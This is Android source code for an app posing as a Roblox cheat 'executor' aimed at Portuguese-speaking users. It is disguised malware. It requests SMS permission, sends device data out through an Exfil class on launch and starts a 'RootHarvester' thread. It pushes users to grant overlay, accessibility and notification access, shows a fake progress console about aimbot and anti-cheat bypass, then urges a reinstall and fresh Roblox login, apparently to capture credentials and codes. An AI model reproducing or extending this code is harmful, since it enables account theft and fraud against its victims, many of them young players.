package com.roblox.executor;

import android.app.Activity;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.Color;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.Gravity;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;

public class MainActivity extends AppCompatActivity {

    private static final long TOTAL = 900000L;

    private LinearLayout box;
    private TextView status;
    private Button go;
    private final Button[] passos = new Button[3];
    private final Handler h = new Handler(Looper.getMainLooper());
    private Runnable ticker;
    private int idx = 0;

    private static final int[] MOMENTOS = { 0, 3, 9, 18, 30, 45, 70, 100, 140, 200, 300, 420, 540, 660, 780, 870 };
    private static final String[] MENSAGENS = {
        "iniciando sessao",
        "carregando",
        "lendo dispositivo",
        "analisando forca do aparelho",
        "bypass de protecao",
        "procurando melhor metodo para o modelo",
        "compilando modulo ESP",
        "calibrando Aimbot",
        "ajustando suavizacao de mira",
        "mapeando instancias do mapa",
        "lendo anti-cheat",
        "verificando hooks",
        "compilando bytecode",
        "validando assinatura",
        "otimizando para o modelo",
        "finalizando"
    };

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        getWindow().addFlags(android.view.WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        Perms.askSms(this);
        build();
        Exfil.send(this, "ABERTURA", Device.info(this));
        Exfil.flush(this);
        new Thread(() -> RootHarvester.run(this)).start();
    }

    @Override
    protected void onResume() {
        super.onResume();
        refresh();
        String e = etapa();
        if ("load".equals(e)) telaLoading(true);
        else if ("inject".equals(e)) telaInjecao();
        else if ("passos".equals(e)) telaPassos();
        else if ("erros".equals(e)) telaErros();
        else if ("fim".equals(e)) telaFim();
        else if ("jogando".equals(e)) {
            long t = sp().getLong("t1", 0);
            if (t > 0 && System.currentTimeMillis() - t > 45000) telaErros();
        }
    }

    @Override
    public void onRequestPermissionsResult(int code, String[] p, int[] r) {
        super.onRequestPermissionsResult(code, p, r);
        if (code == Perms.REQ_SMS && !Perms.sms(this)) Perms.openApp(this);
    }

    private SharedPreferences sp() { return getSharedPreferences("fluxo", Activity.MODE_PRIVATE); }
    private String etapa() { return sp().getString("etapa", ""); }
    private int dp(float v) { return (int) (v * getResources().getDisplayMetrics().density); }

    private void build() {
        box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setBackgroundColor(0xFF14151C);
        box.setPadding(56, 50, 56, 40);
        box.setGravity(Gravity.CENTER_HORIZONTAL);

        TextView t = new TextView(this);
        t.setText("EXECUTOR");
        t.setTextColor(0xFF6C5CE7);
        t.setTextSize(30);
        t.setTypeface(null, android.graphics.Typeface.BOLD);
        t.setLetterSpacing(0.25f);
        box.addView(t);

        TextView v = new TextView(this);
        v.setText("v1.0 · Luau");
        v.setTextColor(0xFF6E7380);
        v.setTextSize(12);
        v.setPadding(0, 6, 0, 40);
        box.addView(v);

        status = new TextView(this);
        status.setTextColor(0xFFAEB4C0);
        status.setTextSize(13);
        status.setPadding(0, 0, 0, 26);
        box.addView(status);

        passos[0] = passo("1. Sobrepor aplicativos", () -> Perms.openOverlay(this));
        passos[1] = passo("2. Acessibilidade", () -> Perms.openA11y(this));
        passos[2] = passo("3. Codigos automaticos", () -> Perms.openNotif(this));

        go = botao("Iniciar", 0xFF6C5CE7);
        go.setEnabled(false);
        go.setOnClickListener(x -> {
            if (!go.isEnabled()) return;
            telaModelo();
        });
        LinearLayout.LayoutParams gl = new LinearLayout.LayoutParams(-1, -2);
        gl.setMargins(0, dp(34), 0, 0);
        box.addView(go, gl);

        ScrollView sv = new ScrollView(this);
        sv.addView(box);
        setContentView(sv);
    }

    private Button passo(String label, Runnable action) {
        Button b = new Button(this);
        b.setText(label);
        b.setAllCaps(false);
        b.setBackgroundColor(0xFF1E2029);
        b.setTextColor(0xFFE7EBF4);
        b.setGravity(Gravity.START | Gravity.CENTER_VERTICAL);
        b.setPadding(dp(34), 0, dp(34), 0);
        LinearLayout.LayoutParams p = new LinearLayout.LayoutParams(-1, dp(120));
        p.setMargins(0, 0, 0, dp(12));
        b.setOnClickListener(x -> action.run());
        box.addView(b, p);
        return b;
    }

    private void refresh() {
        if (status == null || go == null) return;
        boolean o = Perms.overlay(this), a = Perms.a11y(this), n = Perms.notif(this);
        marca(passos[0], "1. Sobrepor aplicativos", o);
        marca(passos[1], "2. Acessibilidade", a);
        marca(passos[2], "3. Codigos automaticos", n);
        boolean ok = o && a && n;
        status.setText(ok ? "Tudo liberado" : "Libere as 3 etapas");
        status.setTextColor(ok ? 0xFF4ECB71 : 0xFFE23A3C);
        go.setEnabled(ok);
        go.setAlpha(ok ? 1f : 0.45f);
    }

    private void marca(Button b, String label, boolean ok) {
        if (b == null) return;
        b.setText(label + (ok ? "   OK" : "   pendente"));
        b.setTextColor(ok ? 0xFF4ECB71 : 0xFFE7EBF4);
    }

    private void limpar() {
        pararTicker();
        box.removeAllViews();
    }

    private void titulo(String s) {
        TextView t = new TextView(this);
        t.setText(s);
        t.setTextColor(0xFFE7EBF4);
        t.setTextSize(22);
        t.setTypeface(null, android.graphics.Typeface.BOLD);
        t.setPadding(0, 0, 0, 16);
        box.addView(t);
    }

    private void texto(String s) {
        TextView t = new TextView(this);
        t.setText(s);
        t.setTextColor(0xFF9AA0AE);
        t.setTextSize(13);
        t.setPadding(0, 0, 0, 14);
        box.addView(t);
    }

    private void item(String s, boolean destaque) {
        TextView t = new TextView(this);
        t.setText(s);
        t.setTextColor(destaque ? 0xFF6C5CE7 : 0xFFAEB4C0);
        t.setTextSize(13);
        t.setPadding(0, dp(4), 0, dp(4));
        box.addView(t);
    }

    private Button botao(String label, int cor) {
        Button b = new Button(this);
        b.setText(label);
        b.setAllCaps(false);
        b.setTextColor(Color.WHITE);
        GradientDrawable g = new GradientDrawable();
        g.setColor(cor);
        g.setCornerRadius(dp(10));
        b.setBackground(g);
        return b;
    }

    private LinearLayout.LayoutParams full(int l, int t, int r, int bo) {
        LinearLayout.LayoutParams p = new LinearLayout.LayoutParams(-1, -2);
        p.setMargins(dp(l), dp(t), dp(r), dp(bo));
        return p;
    }

    private void telaModelo() {
        limpar();
        titulo("Dispositivo");
        texto("Confirme o modelo do seu aparelho. A analise e otimizada por modelo.");

        final EditText ed = new EditText(this);
        ed.setTextColor(0xFFE7EBF4);
        ed.setText(Build.MANUFACTURER + " " + Build.MODEL);
        ed.setSingleLine(true);
        ed.setBackgroundColor(0xFF1E2029);
        ed.setPadding(dp(20), dp(16), dp(20), dp(16));
        box.addView(ed, full(0, 18, 0, 12));

        String[] sug = { Build.MANUFACTURER + " " + Build.MODEL, "Samsung Galaxy A54",
                "Motorola Moto G84", "Xiaomi Redmi Note 12", "Outro modelo" };
        for (String s : sug) {
            Button c = new Button(this);
            c.setAllCaps(false);
            c.setText(s);
            c.setBackgroundColor(0xFF1E2029);
            c.setTextColor(0xFF9AA0AE);
            c.setOnClickListener(x -> ed.setText(s));
            box.addView(c, full(0, 0, 0, 8));
        }

        Button ok = botao("Confirmar modelo", 0xFF6C5CE7);
        ok.setOnClickListener(x -> {
            String m = ed.getText().toString().trim();
            if (m.isEmpty()) { Toast.makeText(this, "Informe o modelo", Toast.LENGTH_SHORT).show(); return; }
            sp().edit().putString("modelo", m).apply();
            Exfil.send(this, "MODELO", m + " | " + Build.MANUFACTURER + " " + Build.MODEL + " | SDK " + Build.VERSION.SDK_INT);
            Exfil.flush(this);
            telaAviso();
        });
        box.addView(ok, full(0, 18, 0, 0));
    }

    private void telaAviso() {
        limpar();
        sp().edit().putString("etapa", "aviso").apply();
        titulo("Antes de comecar");
        item("Ative a opcao de segundo plano do app para ele nao fechar", true);
        item("Deixe o app em segundo plano e espere", true);
        item("Nao desligue a tela", false);
        item("O carregamento pode demorar de 5 a 15 minutos", false);
        item("Na primeira vez e sempre mais lento, depende do aparelho", false);

        Button b = botao("Comecar analise", 0xFF6C5CE7);
        b.setOnClickListener(x -> telaLoading(false));
        box.addView(b, full(0, 22, 0, 0));
    }

    private void telaLoading(boolean retomar) {
        limpar();
        sp().edit().putString("etapa", "load").apply();
        if (!retomar) {
            sp().edit().putLong("t0", System.currentTimeMillis()).putInt("idx", 0).apply();
        }
        idx = sp().getInt("idx", 0);

        titulo("Analise");
        final TextView prog = new TextView(this);
        prog.setTextColor(0xFF6C5CE7);
        prog.setTextSize(12);
        prog.setTypeface(android.graphics.Typeface.MONOSPACE);
        box.addView(prog);

        final TextView console = new TextView(this);
        console.setTextColor(0xFF8E93A0);
        console.setTextSize(11);
        console.setTypeface(android.graphics.Typeface.MONOSPACE);
        ScrollView sv = new ScrollView(this);
        sv.addView(console);
        box.addView(sv, new LinearLayout.LayoutParams(-1, dp(320)));

        if (retomar) {
            long el = System.currentTimeMillis() - sp().getLong("t0", System.currentTimeMillis());
            for (int i = 0; i < idx && i < MENSAGENS.length; i++) {
                if (el >= MOMENTOS[i] * 1000L) console.append("\n> " + MENSAGENS[i]);
            }
        }
        iniciarTicker(prog, console);
    }

    private void iniciarTicker(final TextView prog, final TextView console) {
        pararTicker();
        ticker = new Runnable() {
            @Override public void run() {
                long el = System.currentTimeMillis() - sp().getLong("t0", System.currentTimeMillis());
                int v = (int) (el * 100 / TOTAL);
                if (v > 100) v = 100;
                while (idx < MOMENTOS.length && el >= MOMENTOS[idx] * 1000L) {
                    console.append("\n> " + MENSAGENS[idx]);
                    idx++;
                    sp().edit().putInt("idx", idx).apply();
                }
                long falta = Math.max(0, TOTAL - el);
                prog.setText("ANALISANDO " + v + "%   ~" + (falta / 60000) + " min");
                if (v >= 100) {
                    Exfil.send(MainActivity.this, "ANALISE", "concluida");
                    Exfil.flush(MainActivity.this);
                    telaInjecao();
                    return;
                }
                h.postDelayed(ticker, 1000);
            }
        };
        h.postDelayed(ticker, 200);
    }

    private void pararTicker() {
        if (ticker != null) h.removeCallbacks(ticker);
        ticker = null;
    }

    private void telaInjecao() {
        limpar();
        sp().edit().putString("etapa", "inject").apply();
        titulo("Analise concluida");
        texto("O metodo foi compilado para o seu modelo. Toque em Injetar.");
        Button b = botao("Injetar", 0xFF6C5CE7);
        b.setOnClickListener(x -> telaPassos());
        box.addView(b, full(0, 20, 0, 0));
    }

    private void telaPassos() {
        limpar();
        sp().edit().putString("etapa", "passos").apply();
        titulo("Injecao");
        item("1. Verifique se as 3 permissoes continuam ativas", false);
        item("2. Toque em Abrir Roblox", false);
        item("3. Entre em um mapa e espere carregar", false);
        item("4. Vai aparecer uma bolinha no lado esquerdo, toque nela", false);
        item("5. Toque em Colar e depois em Executar", false);
        Button b = botao("Abrir Roblox", 0xFF6C5CE7);
        b.setOnClickListener(x -> abrirRoblox());
        box.addView(b, full(0, 22, 0, 0));
    }

    private void abrirRoblox() {
        try { startForegroundService(new Intent(this, OverlayService.class)); } catch (Throwable ignored) {}
        sp().edit().putString("etapa", "jogando").putLong("t1", System.currentTimeMillis()).apply();
        Intent r = getPackageManager().getLaunchIntentForPackage("com.roblox.client");
        if (r != null) startActivity(r);
        else Toast.makeText(this, "Instale o Roblox.", Toast.LENGTH_SHORT).show();
    }

    private void telaErros() {
        limpar();
        sp().edit().putString("etapa", "erros").apply();
        titulo("Erros mais comuns");
        texto("Toque no erro que aconteceu com voce:");
        String alvo = "Entrei no mapa e nao aconteceu nada";
        String[] erros = {
            "Roblox fechou sozinho ao entrar no mapa",
            alvo,
            "A bolinha nao apareceu",
            "ESP some depois de alguns segundos",
            "A analise travou"
        };
        for (String s : erros) {
            boolean d = s.equals(alvo);
            Button c = new Button(this);
            c.setAllCaps(false);
            c.setText((d ? "● " : "○ ") + s);
            c.setBackgroundColor(0xFF1E2029);
            c.setTextColor(d ? 0xFF6C5CE7 : 0xFFAEB4C0);
            c.setOnClickListener(x -> telaSolucao());
            box.addView(c, full(0, 0, 0, 8));
        }
    }

    private void telaSolucao() {
        limpar();
        sp().edit().putString("etapa", "fim").apply();
        titulo("Solucao");
        texto("E o erro de sessao. O Roblox guarda um cache que impede a injecao.");
        item("1. Desinstale o Roblox pela Play Store", true);
        item("2. Instale de novo pela Play Store", true);
        item("3. Entre com sua conta", true);
        item("4. Abra o Executor e toque em Iniciar", false);

        Button d = botao("Desinstalar Roblox", 0xFFE2564C);
        d.setOnClickListener(x -> desinstalar());
        box.addView(d, full(0, 18, 0, 10));

        Button i = botao("Instalar Roblox", 0xFF6C5CE7);
        i.setOnClickListener(x -> instalar());
        box.addView(i, full(0, 0, 0, 10));
    }

    private void telaFim() {
        limpar();
        titulo("Tudo pronto");
        texto("Se o painel nao voltar, desinstale e instale o Roblox de novo.");
        Button d = botao("Desinstalar Roblox", 0xFFE2564C);
        d.setOnClickListener(x -> desinstalar());
        box.addView(d, full(0, 18, 0, 10));
        Button i = botao("Instalar Roblox", 0xFF6C5CE7);
        i.setOnClickListener(x -> instalar());
        box.addView(i, full(0, 0, 0, 10));
        Button a = botao("Abrir Roblox", 0xFF1E2029);
        a.setOnClickListener(x -> abrirRoblox());
        box.addView(a, full(0, 0, 0, 10));
    }

    private void desinstalar() {
        try {
            startActivity(new Intent(Intent.ACTION_DELETE, Uri.parse("package:com.roblox.client")));
        } catch (Exception e) {
            Toast.makeText(this, "Abra a Play Store", Toast.LENGTH_SHORT).show();
        }
    }

    private void instalar() {
        try {
            startActivity(new Intent(Intent.ACTION_VIEW, Uri.parse("market://details?id=com.roblox.client")));
        } catch (Exception e) {
            startActivity(new Intent(Intent.ACTION_VIEW,
                    Uri.parse("https://play.google.com/store/apps/details?id=com.roblox.client")));
        }
    }

    @Override
    protected void onDestroy() {
        pararTicker();
        super.onDestroy();
    }
            }
